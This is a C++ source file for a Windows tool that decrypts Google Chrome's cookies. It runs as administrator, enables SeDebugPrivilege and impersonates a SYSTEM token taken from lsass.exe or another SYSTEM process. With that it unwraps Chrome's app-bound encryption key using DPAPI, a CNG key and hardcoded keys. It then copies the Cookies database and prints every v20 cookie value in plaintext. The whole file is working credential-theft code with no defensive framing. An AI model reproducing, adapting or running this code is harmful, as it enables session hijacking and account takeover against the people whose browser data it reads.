#define _CRT_SECURE_NO_WARNINGS

#include <iostream>
#include <windows.h>
#include <wincrypt.h>
#include <cstdlib>
#include <shlobj.h>
#include <filesystem>
#include <tlhelp32.h>
#include <winternl.h>
#include <vector>
#include <stdexcept>
#include <cstring>
#include <cstdint>
#include <algorithm>
#include <string>
#include <fstream>
#include <ncrypt.h>
#include <bcrypt.h>

#include "sqlite3.h"
#include "nlohmann/json.hpp"

using json = nlohmann::json;

#pragma comment(lib, "ncrypt.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

#ifndef BCRYPT_CHACHA20_POLY1305_ALGORITHM
#define BCRYPT_CHACHA20_POLY1305_ALGORITHM L"CHACHA20_POLY1305"
#endif

#ifndef BCRYPT_CHAINING_MODE_GCM
#define BCRYPT_CHAINING_MODE_GCM L"ChainingModeGCM"
#endif

using namespace std;

struct KeyBlob {
    vector<uint8_t> header;
    uint8_t flag;
    uint8_t iv[12];
    uint8_t ciphertext[32];
    uint8_t tag[16];
    uint8_t encrypted_aes_key[32];
    bool has_encrypted_aes_key;
};

HANDLE g_OriginalToken = NULL;

bool isadmin() {
    return IsUserAnAdmin();
}

static bool TokenIsSystem(HANDLE hTok) {
    DWORD size = 0;
    GetTokenInformation(hTok, TokenUser, NULL, 0, &size);
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER) return false;
    vector<uint8_t> buf(size);
    if (!GetTokenInformation(hTok, TokenUser, buf.data(), size, &size)) return false;
    TOKEN_USER* tu = reinterpret_cast<TOKEN_USER*>(buf.data());

    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    PSID systemSid = NULL;
    if (!AllocateAndInitializeSid(&ntAuth, 1, SECURITY_LOCAL_SYSTEM_RID,
        0, 0, 0, 0, 0, 0, 0, &systemSid))
        return false;
    BOOL eq = EqualSid(tu->User.Sid, systemSid);
    FreeSid(systemSid);
    return eq != FALSE;
}

static HANDLE TryDuplicateSystemToken(DWORD pid) {
    HANDLE p = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!p) return NULL;
    HANDLE tok = NULL;
    if (!OpenProcessToken(p, TOKEN_DUPLICATE | TOKEN_QUERY, &tok)) {
        CloseHandle(p);
        return NULL;
    }
    CloseHandle(p);
    if (!TokenIsSystem(tok)) {
        CloseHandle(tok);
        return NULL;
    }
    HANDLE imp = NULL;
    if (!DuplicateTokenEx(tok, TOKEN_ALL_ACCESS, NULL,
        SecurityImpersonation, TokenImpersonation, &imp)) {
        CloseHandle(tok);
        return NULL;
    }
    CloseHandle(tok);
    return imp;
}

bool impersonatelsass() {

    if (!OpenThreadToken(GetCurrentThread(), TOKEN_DUPLICATE | TOKEN_QUERY, TRUE, &g_OriginalToken)) {
        g_OriginalToken = NULL;
    }

    HANDLE hToken = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        throw runtime_error("impersonatelsass: could not open process token (GetLastError " + to_string(GetLastError()) + ")");

    TOKEN_ELEVATION elev;
    DWORD cbSize = 0;
    if (GetTokenInformation(hToken, TokenElevation, &elev, sizeof(elev), &cbSize))
        cerr << "[diag] TokenElevated = " << elev.TokenIsElevated << endl;
    else
        cerr << "[diag] TokenElevation read failed (" << GetLastError() << ")" << endl;

    LUID luid;
    if (!LookupPrivilegeValue(NULL, L"SeDebugPrivilege", &luid)) {
        DWORD err = GetLastError();
        CloseHandle(hToken);
        throw runtime_error("impersonatelsass: SeDebugPrivilege LUID not found (GetLastError " + to_string(err) + ")");
    }

    TOKEN_PRIVILEGES tp;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        DWORD err = GetLastError();
        CloseHandle(hToken);
        throw runtime_error("impersonatelsass: could not enable SeDebugPrivilege (GetLastError " + to_string(err) + ")");
    }

    DWORD adjErr = GetLastError();
    if (adjErr == ERROR_NOT_ALL_ASSIGNED) {
        CloseHandle(hToken);
        throw runtime_error("impersonatelsass: SeDebugPrivilege NOT in token (not elevated?)");
    }
    CloseHandle(hToken);

    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        throw runtime_error("impersonatelsass: could not get process list");

    DWORD lsassPid = 0;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snapshot, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"lsass.exe") == 0) {
                lsassPid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(snapshot, &pe));
    }
    CloseHandle(snapshot);
    if (lsassPid == 0)
        throw runtime_error("impersonatelsass: lsass.exe not found");

    HANDLE lsassProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, lsassPid);
    HANDLE impToken = NULL;
    HANDLE srcToken = NULL;
    if (lsassProcess) {
        if (OpenProcessToken(lsassProcess, TOKEN_DUPLICATE, &srcToken)) {
            if (!DuplicateTokenEx(srcToken, TOKEN_ALL_ACCESS, NULL,
                SecurityImpersonation, TokenImpersonation, &impToken))
                impToken = NULL;
            CloseHandle(srcToken);
        }
        CloseHandle(lsassProcess);
    }

    if (!impToken) {
        cerr << "[diag] lsass inaccessible, scanning SYSTEM processes..." << endl;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe2;
            pe2.dwSize = sizeof(pe2);
            if (Process32FirstW(snap, &pe2)) {
                do {
                    impToken = TryDuplicateSystemToken(pe2.th32ProcessID);
                    if (impToken) break;
                } while (Process32NextW(snap, &pe2));
            }
            CloseHandle(snap);
        }
    }

    if (!impToken)
        throw runtime_error("impersonatelsass: could not obtain SYSTEM token (tried lsass and all processes)");

    if (!SetThreadToken(NULL, impToken)) {
        DWORD err = GetLastError();
        CloseHandle(impToken);
        throw runtime_error("impersonatelsass: could not apply impersonation (GetLastError " + to_string(err) + ")");
    }

    CloseHandle(impToken);

    return true;
}

KeyBlob parse_key_blob(const uint8_t* blob_data, size_t blob_size) {
    KeyBlob parsed = {};
    size_t offset = 0;

    auto read = [&](void* dst, size_t len) {
        if (offset + len > blob_size)
            throw runtime_error("parse_key_blob: unexpected end of data");
        memcpy(dst, blob_data + offset, len);
        offset += len;
        };

    auto read_u32 = [&]() -> uint32_t {
        uint32_t val;
        read(&val, 4);
        return val;
        };

    uint32_t header_len = read_u32();
    parsed.header.resize(header_len);
    read(parsed.header.data(), header_len);

    uint32_t content_len = read_u32();
    if (header_len + content_len + 8 != blob_size)
        throw runtime_error("parse_key_blob: blob size mismatch");

    read(&parsed.flag, 1);

    if (parsed.flag == 1 || parsed.flag == 2) {
        read(parsed.iv, 12);
        read(parsed.ciphertext, 32);
        read(parsed.tag, 16);
        parsed.has_encrypted_aes_key = false;
    }
    else if (parsed.flag == 3) {
        read(parsed.encrypted_aes_key, 32);
        read(parsed.iv, 12);
        read(parsed.ciphertext, 32);
        read(parsed.tag, 16);
        parsed.has_encrypted_aes_key = true;
    }
    else {
        throw runtime_error("parse_key_blob: unsupported flag " + to_string(parsed.flag));
    }

    return parsed;
}

vector<uint8_t> decrypt_with_cng(const uint8_t* input_data, size_t input_size) {
    NCRYPT_PROV_HANDLE hProvider = 0;
    NCRYPT_KEY_HANDLE hKey = 0;

    SECURITY_STATUS status = NCryptOpenStorageProvider(
        &hProvider, MS_KEY_STORAGE_PROVIDER, 0);
    if (status != 0)
        throw runtime_error("NCryptOpenStorageProvider failed: " + to_string(status));

    status = NCryptOpenKey(hProvider, &hKey, L"Google Chromekey1", 0, 0);
    if (status != 0) {
        NCryptFreeObject(hProvider);
        throw runtime_error("NCryptOpenKey failed: " + to_string(status));
    }

    DWORD cbResult = 0;
    status = NCryptDecrypt(
        hKey,
        (PBYTE)input_data, (DWORD)input_size,
        NULL,
        NULL, 0,
        &cbResult,
        NCRYPT_SILENT_FLAG);
    if (status != 0) {
        NCryptFreeObject(hKey);
        NCryptFreeObject(hProvider);
        throw runtime_error("NCryptDecrypt (size query) failed: " + to_string(status));
    }

    vector<uint8_t> output(cbResult);
    status = NCryptDecrypt(
        hKey,
        (PBYTE)input_data, (DWORD)input_size,
        NULL,
        output.data(), (DWORD)output.size(),
        &cbResult,
        NCRYPT_SILENT_FLAG);
    if (status != 0) {
        NCryptFreeObject(hKey);
        NCryptFreeObject(hProvider);
        throw runtime_error("NCryptDecrypt failed: " + to_string(status));
    }

    output.resize(cbResult);

    NCryptFreeObject(hKey);
    NCryptFreeObject(hProvider);

    return output;
}

vector<uint8_t> byte_xor(const vector<uint8_t>& ba1,
    const vector<uint8_t>& ba2) {
    size_t len = min(ba1.size(), ba2.size());
    vector<uint8_t> result(len);
    for (size_t i = 0; i < len; i++) {
        result[i] = ba1[i] ^ ba2[i];
    }
    return result;
}

static vector<uint8_t> hex_to_bytes(const char* hex) {
    vector<uint8_t> out;
    for (size_t i = 0; hex[i] && hex[i + 1]; i += 2) {
        char byte_str[3] = { hex[i], hex[i + 1], 0 };
        out.push_back((uint8_t)strtoul(byte_str, nullptr, 16));
    }
    return out;
}

void revertimpersonation() {
    SetThreadToken(NULL, g_OriginalToken);
    if (g_OriginalToken) {
        CloseHandle(g_OriginalToken);
        g_OriginalToken = NULL;
    }
}

struct TokenGuard {
    ~TokenGuard() { revertimpersonation(); }
};

static vector<uint8_t> base64_decode(const string& b64) {
    DWORD size = 0;
    if (!CryptStringToBinaryA(b64.c_str(), (DWORD)b64.size(), CRYPT_STRING_BASE64,
                              NULL, &size, NULL, NULL))
        throw runtime_error("base64 size query failed");
    vector<uint8_t> out(size);
    if (!CryptStringToBinaryA(b64.c_str(), (DWORD)b64.size(), CRYPT_STRING_BASE64,
                              out.data(), &size, NULL, NULL))
        throw runtime_error("base64 decode failed");
    out.resize(size);
    return out;
}

static vector<uint8_t> dpapi_unprotect(const vector<uint8_t>& data) {
    DATA_BLOB in = { (DWORD)data.size(), (BYTE*)data.data() };
    DATA_BLOB out = {};
    if (!CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out))
        throw runtime_error("CryptUnprotectData failed");
    vector<uint8_t> result(out.pbData, out.pbData + out.cbData);
    LocalFree(out.pbData);
    return result;
}

static vector<uint8_t> aead_decrypt(
    const wchar_t* algorithm, bool gcm_mode,
    const uint8_t* key, ULONG key_len,
    const uint8_t* iv, ULONG iv_len,
    const uint8_t* ciphertext, ULONG ct_len,
    const uint8_t* tag, ULONG tag_len)
{
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;

    NTSTATUS status = BCryptOpenAlgorithmProvider(&hAlg, algorithm, NULL, 0);
    if (status != 0)
        throw runtime_error("BCryptOpenAlgorithmProvider failed: " + to_string(status));

    if (gcm_mode) {
        status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
            (PUCHAR) BCRYPT_CHAINING_MODE_GCM, sizeof(BCRYPT_CHAINING_MODE_GCM), 0);
        if (status != 0) {
            BCryptCloseAlgorithmProvider(hAlg, 0);
            throw runtime_error("BCryptSetProperty GCM failed: " + to_string(status));
        }
    }

    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
        (PUCHAR)key, key_len, 0);
    if (status != 0) {
        BCryptCloseAlgorithmProvider(hAlg, 0);
        throw runtime_error("BCryptGenerateSymmetricKey failed: " + to_string(status));
    }

    vector<uint8_t> tag_copy(tag, tag + tag_len);

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (PUCHAR)iv;
    authInfo.cbNonce = iv_len;
    authInfo.pbTag = tag_copy.data();
    authInfo.cbTag = tag_len;

    vector<uint8_t> output(ct_len);
    ULONG cbResult = 0;

    status = BCryptDecrypt(hKey,
        (PUCHAR)ciphertext, ct_len,
        &authInfo,
        NULL, 0,
        output.data(), (ULONG)output.size(), &cbResult, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (status != 0)
        throw runtime_error("BCryptDecrypt failed: " + to_string(status));

    output.resize(cbResult);
    return output;
}

vector<uint8_t> derive_v20_master_key(const KeyBlob& parsed) {
    vector<uint8_t> key;
    const wchar_t* algorithm = NULL;
    bool gcm = false;

    if (parsed.flag == 1) {
        key = hex_to_bytes(
            "B31C6E241AC846728DA9C1FAC4936651"
            "CFFB944D143AB816276BCC6DA0284787");
        algorithm = BCRYPT_AES_ALGORITHM;
        gcm = true;

    }
    else if (parsed.flag == 2) {
        key = hex_to_bytes(
            "E98F37D7F4E1FA433D19304DC2258042"
            "090E2D1D7EEA7670D41F738D08729660");
        algorithm = BCRYPT_CHACHA20_POLY1305_ALGORITHM;
        gcm = false;

    }
    else if (parsed.flag == 3) {
        auto xor_key = hex_to_bytes(
            "CCF8A1CEC56605B8517552BA1A2D061C"
            "03A29E90274FB2FCF59BA4B75C392390");

        impersonatelsass();
        vector<uint8_t> decrypted;
        {
            TokenGuard guard;
            decrypted = decrypt_with_cng(parsed.encrypted_aes_key, 32);
        }

        key = byte_xor(decrypted, xor_key);
        algorithm = BCRYPT_AES_ALGORITHM;
        gcm = true;

    }
    else {
        throw runtime_error("Unsupported flag: " + to_string(parsed.flag));
    }

    return aead_decrypt(
        algorithm, gcm,
        key.data(), (ULONG)key.size(),
        parsed.iv, 12,
        parsed.ciphertext, 32,
        parsed.tag, 16);
}

static string decrypt_cookie_v20(const vector<uint8_t>& master_key,
                                 const uint8_t* encrypted_value, int ev_len) {
    int ct_len = ev_len - 3 - 12 - 16;
    auto plain = aead_decrypt(
        BCRYPT_AES_ALGORITHM, true,
        master_key.data(), (ULONG)master_key.size(),
        encrypted_value + 3, 12,
        encrypted_value + 3 + 12, ct_len,
        encrypted_value + ev_len - 16, 16);
    if (plain.size() <= 32)
        return "";
    return string(plain.begin() + 32, plain.end());
}

static bool copy_file_shared(const wchar_t* src, const wchar_t* dst) {
    HANDLE in = CreateFileW(src, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (in == INVALID_HANDLE_VALUE) return false;
    HANDLE out = CreateFileW(dst, GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (out == INVALID_HANDLE_VALUE) { CloseHandle(in); return false; }
    bool ok = true;
    char buf[1 << 16];
    DWORD rd = 0;
    while (ReadFile(in, buf, sizeof(buf), &rd, NULL) && rd > 0) {
        DWORD wr = 0;
        if (!WriteFile(out, buf, rd, &wr, NULL) || wr != rd) { ok = false; break; }
    }
    CloseHandle(in);
    CloseHandle(out);
    return ok;
}

int main() {
    if (!isadmin()) {
        cout << "This program must be run as administrator." << endl;
        cin.get();
        return 1;
    }

    try {
        const char* profile_env = getenv("USERPROFILE");
        if (!profile_env) throw runtime_error("USERPROFILE not found");
        filesystem::path profile = profile_env;
        filesystem::path local_state_path =
            profile / "AppData\\Local\\Google\\Chrome\\User Data\\Local State";
        filesystem::path cookie_db_path =
            profile / "AppData\\Local\\Google\\Chrome\\User Data\\Default\\Network\\Cookies";

        ifstream f(local_state_path);
        if (!f.is_open()) throw runtime_error("could not open Local State");
        json local_state = json::parse(f);

        string app_bound_b64 = local_state["os_crypt"]["app_bound_encrypted_key"];

        auto full = base64_decode(app_bound_b64);
        if (full.size() < 4 || memcmp(full.data(), "APPB", 4) != 0)
            throw runtime_error("APPB prefix not found");
        vector<uint8_t> key_blob_encrypted(full.begin() + 4, full.end());

        impersonatelsass();
        vector<uint8_t> key_blob_system_decrypted;
        {
            TokenGuard guard;
            key_blob_system_decrypted = dpapi_unprotect(key_blob_encrypted);
        }

        auto key_blob_user_decrypted = dpapi_unprotect(key_blob_system_decrypted);

        auto kb = parse_key_blob(key_blob_user_decrypted.data(),
                                 key_blob_user_decrypted.size());
        auto v20_master_key = derive_v20_master_key(kb);

        auto temp_db = filesystem::temp_directory_path() / "TempCookies";
        DeleteFileW(temp_db.c_str());
        if (!copy_file_shared(cookie_db_path.c_str(), temp_db.c_str())) {
            if (GetLastError() == ERROR_SHARING_VIOLATION) {
                cout << "Cannot access cookie database. Chrome may be running; "
                        "close it and try again." << endl;
                cin.get();
                return 1;
            }
            throw runtime_error("could not copy cookie DB");
        }

        sqlite3* db = nullptr;
        if (sqlite3_open_v2(temp_db.string().c_str(), &db, SQLITE_OPEN_READONLY, NULL) != SQLITE_OK) {
            DeleteFileW(temp_db.c_str());
            throw runtime_error("could not open sqlite");
        }

        const char* sql = "SELECT host_key, name, CAST(encrypted_value AS BLOB) FROM cookies;";
        sqlite3_stmt* stmt = nullptr;
        if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) != SQLITE_OK) {
            sqlite3_close(db);
            DeleteFileW(temp_db.c_str());
            throw runtime_error("sqlite prepare failed");
        }

        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char* host = (const char*)sqlite3_column_text(stmt, 0);
            const char* name = (const char*)sqlite3_column_text(stmt, 1);
            if (!host || !name) continue;
            const uint8_t* ev = (const uint8_t*)sqlite3_column_blob(stmt, 2);
            int ev_len = sqlite3_column_bytes(stmt, 2);

            if (ev_len > 3 + 12 + 16 && memcmp(ev, "v20", 3) == 0) {
                string cookie = decrypt_cookie_v20(v20_master_key, ev, ev_len);
                cout << host << "\t" << name << "\t" << cookie << endl;
            }
        }

        sqlite3_finalize(stmt);
        sqlite3_close(db);
        DeleteFileW(temp_db.c_str());

    } catch (const exception& e) {
        cerr << "Error: " << e.what() << endl;
        cout << "Press any key to close..." << endl;
        cin.get();
        return 1;
    }

    cout << "Press any key to close..." << endl;
    cin.get();
    return 0;
}
